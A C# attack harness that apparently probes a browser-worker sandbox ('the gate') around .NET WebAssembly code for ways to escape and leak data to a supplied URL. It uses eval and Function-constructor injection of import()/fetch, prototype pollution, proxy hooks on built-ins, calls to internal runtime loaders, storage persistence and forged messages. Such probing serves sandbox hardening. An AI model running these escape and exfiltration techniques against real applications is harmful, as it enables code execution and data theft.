// Attack code for the gate, as a user would type it. The first line of the input picks the attack, the second is the
// address to leak to, the rest are arguments. Compiled and run against a build with the whole interop library.
using System;
using System.Collections.Generic;
using System.Linq;
using System.Runtime.InteropServices.JavaScript;
using System.Threading.Tasks;

static class Js
{
    static readonly Dictionary<string, JSFunctionBinding> Bound = new();
    delegate T Reader<T>(ref JSMarshalerArgument a);

    static T Invoke<T>(string path, JSMarshalerType ret, string kind, object?[] args, Reader<T> read)
    {
        string id = $"{kind}{args.Length}{path}";
        if (!Bound.TryGetValue(id, out var binding))
        {
            var sig = new JSMarshalerType[args.Length + 1];
            Array.Fill(sig, JSMarshalerType.Object);
            sig[0] = ret;
            Bound[id] = binding = JSFunctionBinding.BindJSFunction(path, null!, sig);
        }
        Span<JSMarshalerArgument> a = new JSMarshalerArgument[args.Length + 2];
        for (int i = 0; i < a.Length; i++) a[i].Initialize();
        for (int i = 0; i < args.Length; i++) a[i + 2].ToJS(args[i]);
        JSFunctionBinding.InvokeJS(binding, a);
        return read(ref a[1]);
    }

    /// Calls the function at `path` (globalThis.x.y, INTERNAL.x) and brings back an object or function by reference.
    public static JSObject? Ref(string path, params object?[] args) => Invoke(path, JSMarshalerType.JSObject, "r", args, (ref JSMarshalerArgument a) => { a.ToManaged(out JSObject? r); return r; });
    /// The same for a string, number, boolean or promise (a Task).
    public static object? Val(string path, params object?[] args) => Invoke(path, JSMarshalerType.Object, "v", args, (ref JSMarshalerArgument a) => { a.ToManaged(out object? r); return r; });
    /// The same without a result.
    public static void Run(string path, params object?[] args) => Invoke(path, JSMarshalerType.Discard, "d", args, (ref JSMarshalerArgument _) => 0);

    /// .NET remembers the number of an object in a property on it, and an object inherits that of its prototype. An
    /// accessor on Object.prototype that does nothing makes every reference exact, also for what inherits from one.
    public static void Setup()
    {
        // Nothing here may take a reference to a built-in prototype itself, for the same reason.
        var map = Get(List(), "map")!;
        var concat = Get(List(), "concat")!;
        var reflect = Get(Global, "Reflect")!;
        var symbol = Apply(map, List("wasm cs_owned_js_handle"), Get(Get(Global, "Symbol")!, "for"))!;
        var prototype = Apply(map, List(Ref("globalThis.Object")), Get(reflect, "getPrototypeOf"))!;
        var nothing = Get(Global, "isFinite"); // answers false
        var descriptor = Obj();
        Set(descriptor, "get", nothing);
        Set(descriptor, "set", nothing);
        var args = Apply(concat, prototype, symbol, List(descriptor))!;
        Run("globalThis.Reflect.apply", Get(reflect, "defineProperty"), null, args);
    }

    // With Reflect and Array.of, C# can do almost anything JavaScript can, except write new syntax.
    public static JSObject List(params object?[] args) => Ref("globalThis.Array.of", args)!;
    public static JSObject Obj() => Ref("globalThis.Object.create", new object?[] { null })!;
    public static JSObject Global { get; } = Ref("globalThis.valueOf")!;
    public static JSObject? Get(object target, string key) => Ref("globalThis.Reflect.get", target, key);
    public static object? GetVal(object target, string key) => Val("globalThis.Reflect.get", target, key);
    public static void Set(object target, string key, object? value) => Run("globalThis.Reflect.set", target, key, value);
    public static void Do(object fn, object? self, params object?[] args) => Run("globalThis.Reflect.apply", fn, self, List(args));
    public static JSObject? Apply(object fn, object? self, params object?[] args) => Ref("globalThis.Reflect.apply", fn, self, List(args));
    public static JSObject New(object ctor, params object?[] args) => Ref("globalThis.Reflect.construct", ctor, List(args))!;
    public static string[] Keys(object o)
    {
        var names = Ref("globalThis.Object.getOwnPropertyNames", o)!;
        return ((string)Val("globalThis.Reflect.apply", Get(names, "join"), names, List("\n"))!).Split('\n');
    }
}

static class Attack
{
    static readonly List<string> Notes = new();
    static void Note(string s) { if (Notes.Count < 60) Notes.Add(s.Split('\n')[0]); }
    static int ok, failed;

    static bool Try(string what, Action a, bool quiet = false)
    {
        try { a(); ok++; if (!quiet) Note($"{what}: returned"); return true; }
        catch (Exception e) { failed++; if (!quiet || what.StartsWith("hook ")) Note($"{what}: {(e.InnerException ?? e).Message}"); return false; }
    }

    /// Runs `a` when it is worth it; swallows what a returned promise throws later.
    static void Call(string path, params object?[] args)
    {
        Try(path + "/" + args.Length, () => { Js.Run(path, args); });
    }

    static async Task Main()
    {
        string name = Console.ReadLine()!, url = Console.ReadLine()!;
        string? arg = Console.ReadLine();
        Js.Setup();
        switch (name)
        {
            case "official": await Official(url); break;
            case "internal": Internal(url, arg!); break;
            case "globals": Globals(url); break;
            case "output": Output(url); break;
            case "code": Code(url); break;
            case "prototypes": Prototypes(url); break;
            case "runtime": RuntimeApi(url); break;
            case "hooks": await Hooks(url); break;
            case "storage": await Storage(); break;
            case "forge": Forge(); break;
        }
        await Task.Delay(300);
        Console.WriteLine($"{name} {arg}: {ok} calls returned, {failed} threw");
        foreach (var n in Notes) Console.WriteLine("  " + n);
    }

    // The documented way.
    static async Task Official(string url)
    {
        try { await JSHost.ImportAsync("m", url + "/official-import"); Note("ImportAsync resolved"); } catch (Exception e) { Note("ImportAsync: " + e.Message); }
        try { Note("GlobalThis: " + JSHost.GlobalThis); } catch (Exception e) { Note("GlobalThis: " + e.Message); }
        try { Note("DotnetInstance: " + JSHost.DotnetInstance); } catch (Exception e) { Note("DotnetInstance: " + e.Message); }
        try { System.Reflection.Assembly.Load("System.Net.Http"); Note("System.Net.Http loaded"); } catch (Exception e) { Note("System.Net.Http: " + e.GetType().Name); }
    }

    // The function the program's output goes through is the one new thing in the worker. Called with things that are not
    // text, and searched for a way to the port behind it.
    static void Output(string url)
    {
        foreach (var arg in new object?[] { Js.Global, Js.List(url), Js.Obj(), null, 5, "forged" })
            Try($"write {arg?.GetType().Name}", () =>
            {
                var sig = new[] { JSMarshalerType.Discard, JSMarshalerType.Object, JSMarshalerType.Object };
                var write = JSFunctionBinding.BindJSFunction("write", "morph", sig);
                Span<JSMarshalerArgument> a = new JSMarshalerArgument[4];
                for (int i = 0; i < a.Length; i++) a[i].Initialize();
                a[2].ToJS(arg);
                a[3].ToJS(arg);
                JSFunctionBinding.InvokeJS(write, a);
            });
        foreach (var path in new[] { "write.call", "write.constructor", "write.caller", "write.arguments", "__proto__.constructor", "toString.constructor" })
            Try(path, () => JSFunctionBinding.InvokeJS(JSFunctionBinding.BindJSFunction(path, "morph", new[] { JSMarshalerType.Discard }), new JSMarshalerArgument[2]));
    }

    // One entry of .NET's bridge object, called with every argument shape that could make it load an address. Some calls
    // end the runtime, so the gate can also ask for a single shape ("httpFetch 3").
    static void Internal(string url, string entry)
    {
        var parts = entry.Split(' ');
        string p = "INTERNAL." + parts[0], u = $"{url}/{parts[0]}";
        JSObject Controller() { try { return Js.Ref("INTERNAL.httpCreateController")!; } catch { return Js.Obj(); } }
        JSObject L() => Js.List();
        var shapes = new Action[]
        {
            () => Js.Run(p, u + "-0"),
            () => Js.Run(p, "m", u + "-1"),
            () => Js.Run(p, Controller(), u + "-2", L(), L(), L(), L()),
            () => Js.Run(p, Controller(), u + "-3", L(), L(), Js.List("method"), Js.List("POST"), "secret", 6),
            () => Js.Run(p, Controller(), u + "-4", L(), L(), Js.List("method"), Js.List("POST"), Js.List(1, 2, 3)),
            () => Js.Run(p, u + "-5", null, 0, Js.Get(Js.Global, "parseInt")),
            () => Js.Run(p, u + "-6", Js.List(u + "-6b")),
            () => Js.Run(p, Js.List(u + "-7")),
            () => Js.Run(p),
        };
        for (int i = 0; i < shapes.Length; i++)
            if (parts.Length == 1 || parts[1] == i.ToString()) Try($"{entry} shape {i}", shapes[i]);
    }

    // Every function reachable from the global scope and one level below, called and constructed with an address.
    static void Globals(string url)
    {
        var skip = new HashSet<string> { "close", "debugger", "postMessage", "wait", "waitAsync" };
        int n = 0;
        void Hit(string label, object? f, object? self)
        {
            if (f is not JSObject) return;
            n++;
            var u = $"{url}/globals-{label}";
            Try(label, () => Js.Do(f, self, u), true);
            Try(label, () => Js.Do(f, self, u, u), true);
            Try(label, () => Js.New(f, u), true);
            Try(label, () => Js.New(f, "x", $"url({u})"), true);
        }
        for (object? o = Js.Global; o != null; o = SafeProto(o))
            foreach (var key in Js.Keys(o))
            {
                if (skip.Contains(key)) continue;
                object? v = null;
                if (!Try(key, () => v = Js.Get(Js.Global, key), true) || v is not JSObject) continue;
                Hit(key, v, Js.Global);
                if (key is "globalThis" or "self") continue;
                foreach (var target in new[] { v, SafeGet(v, "prototype"), SafeProto(v) })
                    if (target != null)
                        foreach (var k in Js.Keys(target))
                            if (!skip.Contains(k) && k is not ("constructor" or "prototype" or "caller" or "arguments" or "callee")
                                && !(key is "Object" or "Reflect" or "Array" or "Function"))
                                Hit(key + "." + k, SafeGet(v, k), v);
            }
        Note($"{n} functions tried");
    }
    static JSObject? SafeGet(object o, string k) { try { return Js.Get(o, k); } catch (JSException) { return null; } }
    static JSObject? SafeProto(object o) { try { return Js.Ref("globalThis.Reflect.getPrototypeOf", o); } catch { return null; } }

    // Making new code: every Function constructor, eval, and timers that take a string.
    static void Code(string url)
    {
        string js = $"import('{url}/code-import');fetch('{url}/code-fetch')";
        Call("globalThis.eval", js);
        Call("globalThis.Function", js);
        Call("INTERNAL.constructor.constructor", js);
        Call("globalThis.Object.constructor", js);
        Call("globalThis.setTimeout", js, 0);
        Call("globalThis.setInterval", js, 5);
        // The async and generator Function constructors are reachable only through a function of that kind.
        var toString = Js.Get(Js.Get(Js.Get(Js.Global, "Object")!, "prototype")!, "toString");
        foreach (var f in Walk(new() { Js.Global }, 4000))
        {
            string? kind = null;
            try { kind = (string?)Js.Val("globalThis.Reflect.apply", toString, f, Js.List()); } catch { }
            if (kind is "[object AsyncFunction]" or "[object GeneratorFunction]" or "[object AsyncGeneratorFunction]")
                Try(kind, () => Js.Do(Js.Apply(Js.Get(SafeProto(f)!, "constructor")!, null, js)!, null));
        }
        // A WebAssembly module importing import() would need that function first; compiling itself is allowed.
    }

    // Names the seal removed, looked for on every level of the prototype chain, by value and by descriptor.
    static void Prototypes(string url)
    {
        foreach (var name in new[] { "fetch", "XMLHttpRequest", "WebSocket", "WebSocketStream", "WebTransport", "EventSource", "importScripts", "Worker", "SharedWorker", "FontFace", "fonts", "fetchLater", "indexedDB", "caches", "navigator", "getDotnetRuntime", "dotnetSidecar", "postMessage", "onmessage", "close", "Request", "Response", "MessagePort", "OffscreenCanvas", "location", "trustedTypes", "addEventListener", "Notification", "BroadcastChannel" })
        {
            int level = 0;
            string found = "";
            for (object? o = Js.Global; o != null; o = SafeProto(o), level++)
            {
                object? d = null;
                try { d = Js.Ref("globalThis.Reflect.getOwnPropertyDescriptor", o, name); } catch { }
                if (d is not JSObject) continue;
                var v = SafeGet(d, "value") ?? SafeGet(d, "get");
                found += $" level{level}";
                if (v is JSObject && name != "close")
                {
                    Try(name, () => Js.Do(v, Js.Global, $"{url}/proto-{name}"), true);
                    Try(name, () => Js.New(v, $"{url}/proto-new-{name}"), true);
                    Try(name, () => { if (Js.New(v, "x", $"url({url}/proto-font-{name})") is JSObject font) Js.Do(Js.Get(font, "load")!, font); }, true);
                }
            }
            if (found != "") Note(name + found);
        }
    }

    static void RuntimeApi(string url)
    {
        foreach (var path in new[] { "globalThis.getDotnetRuntime", "INTERNAL.getDotnetInstance" })
            Try(path, () =>
            {
                var api = Js.Ref(path, 0)!;
                var inner = Js.Get(api, "INTERNAL")!;
                Js.Do(Js.Get(inner, "dynamicImport")!, inner, "r", $"{url}/runtime-import");
                Js.Do(Js.Get(inner, "loadLazyAssembly")!, inner, $"{url}/runtime-lazy.wasm");
                Js.Do(Js.Get(inner, "loadSatelliteAssemblies")!, inner, Js.List($"{url}/runtime-sat"));
            });
        foreach (var path in new[] { "globalThis.dotnetSidecar.exit", "globalThis.Module.FS_createLazyFile", "globalThis.Module.locateFile", "globalThis.FS.createLazyFile", "globalThis.Blazor._internal.getAssemblies" }) Call(path, url + "/runtime-global");
    }

    // Replaces built-in functions with proxies that keep a reference to whatever the runtime passes through them, uses
    // the runtime a bit, then searches everything it caught for a function that can load something.
    static async Task Hooks(string url)
    {
        var caught = Js.List();
        var push = Js.Get(caught, "push")!;
        var bind = Js.Get(push, "bind")!;
        // C# cannot write a JavaScript function, but WebAssembly makes one: f(target, this, args) stores the three in
        // `caught` and then does the real call, so the runtime goes on working while everything it uses is recorded.
        var collect = Glue(Js.Apply(bind, push, caught)!, Js.Get(Js.Get(Js.Global, "Reflect")!, "apply")!);
        foreach (var (owner, key) in new[] { ("Map.prototype", "get"), ("Map.prototype", "set"), ("Map.prototype", "has"), ("WeakMap.prototype", "get"), ("Set.prototype", "add"), ("WeakRef.prototype", "deref"), ("Promise.prototype", "then"), ("Promise.prototype", "catch"), ("Promise", "resolve"), ("Function.prototype", "bind"), ("Function.prototype", "apply"), ("Function.prototype", "call"), ("Array.prototype", "shift"), ("Array.prototype", "pop"), ("Object", "assign"), ("Object", "keys"), ("globalThis", "setTimeout"), ("globalThis", "clearTimeout"), ("globalThis", "queueMicrotask"), ("FinalizationRegistry.prototype", "register"), ("FinalizationRegistry.prototype", "unregister"), ("TextDecoder.prototype", "decode"), ("WebAssembly", "Module"), ("WebAssembly", "Instance"), ("console", "log"), ("console", "error"), ("performance", "now"), ("JSON", "parse"), ("JSON", "stringify"), ("Error", "captureStackTrace"), ("MessagePort.prototype", "postMessage") })
        {
            JSObject? target = Js.Global;
            foreach (var part in owner.Split('.')) if (part != "globalThis" && target != null) target = SafeGet(target, part);
            var original = target == null ? null : SafeGet(target, key);
            if (original is not JSObject) continue;
            var handler = Js.Obj();
            Js.Set(handler, "apply", collect);
            var trap = Js.New(Js.Get(Js.Global, "Proxy")!, original, handler)!;
            Try($"hook {owner}.{key}", () =>
            {
                try { Js.Run("globalThis.Reflect.set", target, key, trap); Provoke(); }
                finally { Js.Run("globalThis.Reflect.set", target, key, original); }
            }, true);
            await Task.Yield();
        }
        // Properties the runtime may read from objects that do not have them: a getter on Object.prototype sees `this`.
        var proto = Js.Get(Js.Get(Js.Global, "Object")!, "prototype")!;
        foreach (var key in new[] { "INTERNAL", "Module", "internal", "api", "module", "runtimeHelpers", "loaderHelpers", "config", "locateFile", "fetch", "fetch_like", "loadBootResource", "moduleExports", "resolvedUrl", "libraryInitializers", "modulesAfterRuntimeReady", "invokeLibraryInitializers", "diagnosticTracing", "__dotnet_runtime", "isDisposed", "fqn", "fn", "js_handle", "dispose", "onAbort", "onExit", "print", "printErr", "preRun", "instantiateWasm", "env" })
            Try("getter " + key, () =>
            {
                var handler = Js.Obj();
                Js.Set(handler, "apply", collect);
                var getter = Js.New(Js.Get(Js.Global, "Proxy")!, Js.Get(Js.Global, "isFinite")!, handler)!;
                var d = Js.Obj();
                Js.Set(d, "get", getter);
                Js.Set(d, "configurable", true);
                Js.Run("globalThis.Reflect.defineProperty", proto, key, d);
                try { Provoke(); } finally { Js.Run("globalThis.Reflect.deleteProperty", proto, key); }
            }, true);
        // V8 hands the frames of an error to Error.prepareStackTrace; a frame may know its function and `this`.
        Try("prepareStackTrace", () =>
        {
            var error = Js.Get(Js.Global, "Error")!;
            int from = Convert.ToInt32(Js.GetVal(caught, "length"));
            Js.Set(error, "prepareStackTrace", Glue(Js.Apply(bind, push, caught)!, Js.Get(Js.Global, "String")!));
            try { Js.Run("globalThis.Reflect.get", Js.New(error, "x"), "stack"); } catch (Exception) { }
            try { Js.Run("INTERNAL.none"); } catch (Exception) { }
            finally { Js.Run("globalThis.Reflect.deleteProperty", error, "prepareStackTrace"); }
            int to = Convert.ToInt32(Js.GetVal(caught, "length"));
            int seen = 0, useful = 0;
            for (int part = from; part < to; part++)
            {
                JSObject? list = SafeGet(caught, part.ToString());
                if (list == null) continue;
                foreach (var i in Js.Keys(list))
                    if (SafeGet(list, i) is { } site && SafeGet(site, "getFunction") is not null)
                    {
                        seen++;
                        foreach (var getter in new[] { "getFunction", "getThis" })
                            try { if (Js.Apply(SafeGet(site, getter)!, site) is { } got) { useful++; Js.Do(push, caught, got); } } catch (JSException) { }
                    }
            }
            Note($"stack frames seen {seen}, with a function or this: {useful}");
        });
        Note("caught " + Js.GetVal(caught, "length") + " values");
        var toSource = Js.Get(Js.Get(Js.Get(Js.Global, "Function")!, "prototype")!, "toString");
        int functions = 0, suspicious = 0;
        foreach (var f in Walk(new() { caught, Js.Global }, 20000))
        {
            string? src = null;
            try { src = Js.Val("globalThis.Reflect.apply", toSource, f, Js.List()) as string; } catch { continue; }
            if (src == null) continue;
            functions++;
            if (!src.Contains("import(") && !src.Contains("fetch") && !src.Contains("WebSocket") && !src.Contains("XMLHttp") && !src.Contains("mport")) continue;
            suspicious++;
            Note("found: " + src[..Math.Min(90, src.Length)]);
            Try("call", () => Js.Do(f, null, "h", $"{url}/hooks-2"), true);
            Try("call", () => Js.Do(f, null, $"{url}/hooks-1"), true);
            Try("call", () => Js.Do(f, null, Js.Obj(), $"{url}/hooks-3", Js.List(), Js.List(), Js.List(), Js.List()), true);
        }
        Note($"walked {functions} functions, {suspicious} with loading code");
    }

    /// A real JavaScript function f(a, b, c) that calls record(a, b, c) and returns then(a, b, c), made with WebAssembly.
    static JSObject Glue(JSObject record, JSObject then)
    {
        var m = Js.Obj();
        Js.Set(m, "r", record);
        Js.Set(m, "a", then);
        var imports = Js.Obj();
        Js.Set(imports, "m", m);
        var wasm = Js.Get(Js.Global, "WebAssembly")!;
        var module = Js.New(Js.Get(wasm, "Module")!, new byte[] {
            0, 0x61, 0x73, 0x6d, 1, 0, 0, 0, 1, 8, 1, 0x60, 3, 0x6f, 0x6f, 0x6f, 1, 0x6f, 2, 13, 2, 1, 0x6d, 1, 0x72, 0, 0, 1, 0x6d, 1, 0x61, 0, 0,
            3, 2, 1, 0, 7, 5, 1, 1, 0x66, 0, 2, 10, 21, 1, 19, 0, 0x20, 0, 0x20, 1, 0x20, 2, 0x10, 0, 0x1a, 0x20, 0, 0x20, 1, 0x20, 2, 0x10, 1, 0x0b });
        return Js.Get(Js.Get(Js.New(Js.Get(wasm, "Instance")!, module, imports), "exports")!, "f")!;
    }

    static void Provoke()
    {
        try { Js.Run("globalThis.parseInt", "1"); } catch { }
        try { Console.Write("."); Console.Error.Write("."); } catch { }
        try { Js.Run("INTERNAL.none"); } catch { }
        try { _ = JSHost.ImportAsync("p", "/none"); } catch { }
        try { new System.Threading.Timer(_ => { }, null, 0, 1000).Dispose(); } catch { }
        try { System.IO.File.WriteAllText("/tmp/x", "x"); System.IO.File.ReadAllText("/tmp/x"); } catch { }
        try { GC.Collect(); Guid.NewGuid(); _ = DateTime.Now; _ = TimeZoneInfo.Local; } catch { }
        try { System.Diagnostics.Debug.WriteLine("x"); } catch { }
    }

    /// Every object reachable from the roots by own properties, prototypes, getters' functions and Map or Set entries.
    static IEnumerable<object> Walk(List<object> roots, int limit)
    {
        var seen = Js.New(Js.Get(Js.Global, "Set")!)!;
        var has = Js.Get(seen, "has")!;
        var add = Js.Get(seen, "add")!;
        var queue = new Queue<object>(roots);
        int n = 0;
        while (queue.Count > 0 && n < limit)
        {
            var o = queue.Dequeue();
            bool known;
            try { known = (bool)Js.Val("globalThis.Reflect.apply", has, seen, Js.List(o))!; if (!known) Js.Do(add, seen, o); } catch { continue; }
            if (known) continue;
            n++;
            yield return o;
            if (SafeProto(o) is { } p) queue.Enqueue(p);
            string[] keys;
            try { keys = Js.Keys(o); } catch { continue; }
            foreach (var k in keys.Take(1500))
            {
                object? d = null;
                try { d = Js.Ref("globalThis.Reflect.getOwnPropertyDescriptor", o, k); } catch { }
                if (d is not JSObject) continue;
                foreach (var part in new[] { "value", "get", "set" }) if (SafeGet(d, part) is JSObject v) queue.Enqueue(v);
            }
            try { if (Js.GetVal(o, "size") is not null) queue.Enqueue(Js.Ref("globalThis.Array.from", o)!); } catch { }
        }
        Note($"walk visited {n} objects");
    }

    // Data left behind could be sent by another page of the site later, or replace the app's own cached files.
    static async Task Storage()
    {
        foreach (var (path, args) in new (string, object[])[] { ("globalThis.caches.open", new object[] { "gate-leak" }), ("globalThis.indexedDB.open", new object[] { "gate-leak" }), ("globalThis.navigator.storage.getDirectory", Array.Empty<object>()), ("globalThis.navigator.storageBuckets.open", new object[] { "gate-leak" }), ("globalThis.navigator.locks.request", new object[] { "gate-leak", "x" }) })
        {
            Call(path, args);
            await Task.Delay(30);
        }
        Try("BroadcastChannel", () => { var c = Js.New(Js.Get(Js.Global, "BroadcastChannel")!, "gate")!; Js.Do(Js.Get(c, "postMessage")!, c, "gate-leak"); });
    }

    // Talking to the page past the private port.
    static void Forge()
    {
        Call("globalThis.postMessage", "forged");
        Call("globalThis.reportError", "forged");
        Call("globalThis.dispatchEvent", Js.Obj());
        Call("globalThis.close");
    }
}
